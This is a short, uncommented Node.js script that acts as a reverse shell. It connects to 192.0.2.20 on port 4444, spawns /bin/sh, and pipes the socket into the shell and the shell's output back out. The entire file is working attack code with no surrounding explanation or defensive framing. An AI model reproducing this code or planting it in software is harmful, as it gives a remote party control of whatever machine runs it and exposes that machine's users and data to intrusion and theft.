const net = require("net");
const { spawn } = require("child_process");

const socket = net.connect(4444, "192.0.2.20", () => {
  const shell = spawn("/bin/sh", []);
  socket.pipe(shell.stdin);
  shell.stdout.pipe(socket);
});
